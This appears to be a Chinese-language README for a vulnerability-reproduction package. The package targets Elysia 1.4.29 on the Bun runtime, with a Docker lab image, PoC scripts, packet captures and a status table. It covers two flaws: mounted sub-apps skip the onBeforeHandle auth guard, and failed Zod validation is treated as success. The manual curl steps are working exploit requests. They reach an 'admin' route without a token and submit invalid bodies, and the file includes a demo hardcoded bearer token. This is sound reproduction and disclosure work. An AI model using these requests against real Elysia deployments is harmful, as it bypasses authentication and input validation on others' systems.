# Elysia 1.4.29 —— 复现镜像 + CVE-2026-156669 / CVE-2026-156670 复现交付

本目录是交付根目录。包含一个基于 npm `elysia@1.4.29`（Bun 运行时）的复现镜像（`role=repro`）与
两条同产品漏洞的复现三件套（PoC / PCAP / 报告）：

- `CVE-2026-156669`（CVSS 3.1 **8.2 HIGH**，CWE-863 / 公告 CWE-288）：`aot: false` 时，父应用用
  `app.mount(subApp)` 挂载的子应用由动态处理器在 hook 管线之前 early return 应答，
  `onBeforeHandle` 认证守卫被静默跳过，未认证请求可以直接访问挂载子应用的路由。1.4.31 修复。
- `CVE-2026-156670`（CVSS 3.1 **7.5 HIGH**，CWE-20）：`aot: false` 时动态适配器以「校验结果是否
  等于布尔 `false`」判断校验失败，Standard Schema（Zod 等）失败时返回带 `issues` 的对象，
  于是失败校验被当成成功，违规 body 进入 handler 而不是返回 422。1.4.30 修复。

交付契约与证据：

- `MANIFEST.json` —— 镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP sha256/帧数
- `REPORT-CVE-2026-156669.md` / `REPORT-CVE-2026-156670.md` —— 漏洞复现报告
- `poc/cve-2026-156669.py` / `poc/cve-2026-156670.py` —— 可独立运行的 PoC（末行 `REPRO_VERDICT:`）
- `evidence/CVE-2026-156669.pcap` / `evidence/CVE-2026-156670.pcap` + `SHA256SUMS` + `MAP.tsv`
- `elysia_1.4.29.tar` —— 镜像交付物（校验以 MANIFEST 的 `tar_sha256`/`tar_bytes` 为准）

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156669 | PASS | 62 | evidence/CVE-2026-156669.pcap | poc/cve-2026-156669.py | REPORT-CVE-2026-156669.md | elysia 1.4.29 aot:false: parent guard blocks own /api/private (HTTP 401 no token, 200 with token) but mounted /admin/data without token returned HTTP 200 with secret MOUNTED-SECRET-9c1f and POST /items HTTP 200 created=true; nonce RV-292cadd3f1ac9f8739734313 echoed |
| CVE-2026-156670 | PASS | 58 | evidence/CVE-2026-156670.pcap | poc/cve-2026-156670.py | REPORT-CVE-2026-156670.md | elysia 1.4.29 aot:false: valid body HTTP 200 received==input; invalid Zod bodies [{'name': 'x', 'age': 'abc'}, {'name': 'bob', 'age': 15}, {}] all got HTTP 200 with accepted=true and Zod issues (validation failure treated as success, handler ran) instead of 422; nonce RV-528738583a15a409cab2f759 echoed |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'elysia:1.4.29$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

说明：本地构建标签带本机私有命名空间前缀（见 `docker images` 输出与 tar 内 RepoTags），
MANIFEST 的 `image.tag` 只记录 `elysia:1.4.29` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 镜像构成（与上游的差异）

- 基础镜像 `oven/bun:1.4.4-slim`（经本机镜像加速器拉取）；`bun install --production` 安装
  固化版本 `elysia@1.4.29`、`zod@3.25.76`（共 18 个包）。
- 构建材料归档在兄弟目录 `elysia_1.4.29_build/`：
  - `docker/` —— 复现镜像的 `Dockerfile`、`app.js`、`package.json`
  - `docker-fixed/` —— 对照镜像 `elysia@1.4.31` 的同款应用与 `Dockerfile`（**未交付**，仅用于报告里的修复对照）
- `app.js` 是一个最小 Elysia 演示应用，全部实例以 `new Elysia({ aot: false })` 创建，监听 `0.0.0.0:3000`：
  - `GET /healthz` —— 存活校验 + 已装 `elysia` / `zod` 版本（在守卫之前注册，无需认证）
  - `POST /api/validate` —— CVE-2026-156670 落点：body schema 为
    `z.object({ name: z.string().min(2), age: z.number().int().min(18) })`，
    handler 返回 `{"accepted":true,"received":<body>,"nonce":<X-Repro-Nonce>}`
  - `onBeforeHandle` 认证守卫（注册在 `/api/validate` 之后、下列路由之前）：要求
    `Authorization: Bearer <ADMIN_TOKEN>`，不匹配返回 401
  - `GET /api/private` —— 父应用自有受保护路由（对照：无 token 401、带 token 200）
  - `app.mount(subApp)` —— CVE-2026-156669 落点：子应用提供 `GET /admin/data`
    （返回 `{"secret":"MOUNTED-SECRET-9c1f",...}`）与 `POST /items`；子应用自身不校验认证，
    依赖父应用守卫
  - 所有响应把请求头 `X-Repro-Nonce` 回显到 JSON 的 `nonce` 字段，用于 PCAP 绑定
- 镜像内不需要任何配置文件改动；无数据库、无外网依赖。

## 启动与访问

```bash
docker run -dP --name elysia156669-target "$IMG"   # -P 每次随机映射端口
PORT=$(docker port elysia156669-target 3000/tcp | sed -n '1s/.*://p')
curl --noproxy '*' "http://127.0.0.1:$PORT/healthz"
# {"status":"ok","elysia":"1.4.29","zod":"3.25.76","nonce":""}
```

访问宿主机映射端口务必带 `--noproxy '*'`（PoC 用 `urllib` 显式禁用代理）。

可用环境变量（`docker run -e`）：

| 变量 | 默认 | 说明 |
|---|---|---|
| `PORT` | `3000` | 容器内监听端口（改了记得映射对应端口） |
| `ADMIN_TOKEN` | `repro-admin-token-7f3a` | 演示用 Bearer token；**仅为复现方便，属弱口令/硬编码，切勿用于真实环境** |

## 默认凭据

镜像内**没有**账号/口令体系或数据库。演示应用只有一个硬编码的 Bearer token
`repro-admin-token-7f3a`（可用 `ADMIN_TOKEN` 覆盖），用于构造「守卫存在但被 mount 跳过」的对照。

**安全声明**：这是本地漏洞复现镜像，演示 token 是弱/公开凭据；`docker run -P` 默认发布到宿主所有
接口，**严禁暴露到公网或不可信网络**，验证完请 `docker rm -f elysia156669-target`。

## 一键动态验证（抓包 + nonce 绑定 + 回写 MANIFEST）

```bash
# CVE-2026-156669（约 3 s；62 帧）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-156669.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-156669 \
    --capture-port "$PORT" --iface lo --force --update-manifest --project "$PWD"
# 末行应为 REPRO_VERIFY: PASS

# CVE-2026-156670（约 3 s；58 帧）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-156670.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-156670 \
    --capture-port "$PORT" --iface lo --force --update-manifest --project "$PWD"
# 末行应为 REPRO_VERIFY: PASS
```

PoC 的 `--fixed-target` 可选参数可指向另起的 1.4.31 对照容器（见报告 §4 步骤 5），
额外断言修复版行为（156669 无 token → 401；156670 违规 body → 422）。

## 手工最小复现

```bash
# CVE-2026-156669：父应用守卫生效（对照），但挂载子应用绕过守卫（触发）
curl --noproxy '*' -sS -w ' [%{http_code}]\n' "http://127.0.0.1:$PORT/api/private"        # 401
curl --noproxy '*' -sS -H 'Authorization: Bearer repro-admin-token-7f3a' \
     -w ' [%{http_code}]\n' "http://127.0.0.1:$PORT/api/private"                          # 200
curl --noproxy '*' -sS -w ' [%{http_code}]\n' "http://127.0.0.1:$PORT/admin/data"        # 200 (应为 401)
curl --noproxy '*' -sS -X POST -H 'Content-Type: application/json' \
     -d '{"item":"poison"}' -w ' [%{http_code}]\n' "http://127.0.0.1:$PORT/items"        # 200

# CVE-2026-156670：合法 body 正常，违规 body 仍 200（应为 422）
curl --noproxy '*' -sS -X POST -H 'Content-Type: application/json' \
     -d '{"name":"alice","age":30}' -w ' [%{http_code}]\n' "http://127.0.0.1:$PORT/api/validate"   # 200
curl --noproxy '*' -sS -X POST -H 'Content-Type: application/json' \
     -d '{"name":"x","age":"abc"}' -w ' [%{http_code}]\n' "http://127.0.0.1:$PORT/api/validate"    # 200 + issues
```

## 已知现象（非缺陷，避免误判镜像坏了）

1. **两条漏洞都以 `aot: false` 为前提**：镜像里所有 Elysia 实例都显式传了 `aot: false`。
   默认 `aot: true` 不会走动态处理器，两条都不触发；这不是镜像坏了，是复现条件。
2. **`POST /api/validate` 违规 body 的 `received` 是 Zod 的失败结果对象**（`{"issues":[...]}`），
   不是原始输入：`aot: false` 下校验结果对象被当作已校验的 `body` 传给 handler。handler 仍返回
   HTTP 200 `accepted:true`，这就是漏洞表现（校验没有拦成 422）。
3. **带前缀的 `app.mount('/sub', subApp)` 在 `aot: false` 下返回 404**（上游公告注明的失败关闭行为），
   所以演示应用用 `app.mount(subApp)` 挂到根，不是镜像配错。
4. `GET /healthz` 在认证守卫之前注册，无 token 也可访问，用于探活/查版本。
5. 响应里的 `nonce` 字段只是回显请求头 `X-Repro-Nonce`（PoC 用来绑定 PCAP），不是业务数据。

## 这个环境不展示什么（边界）

- 只复现 npm `elysia@1.4.29` 在 **`aot: false`** 下的行为；未覆盖 `aot: true` 默认模式，
  也不要据此断言默认配置受影响。
- 156669 只演示 `onBeforeHandle` 认证守卫被跳过（公告指出 `derive` / `resolve` / `onTransform` /
  `onAfterHandle` 同样被同一 early return 跳过，本镜像未逐一断言）。
- 156670 只演示 body 校验；query / params / headers / cookies 的 Standard Schema 校验未逐一验证。
- 修复对照（1.4.31）镜像**未交付**，只在报告中记录了另起容器的实测结果；交付 PCAP 只覆盖
  漏洞版 1.4.29 的验证运行。
- 未做 NVD/CVE.org 关键词扩展复现（本批已指定同产品两条 CVE，不满足单种子扩展条件）。
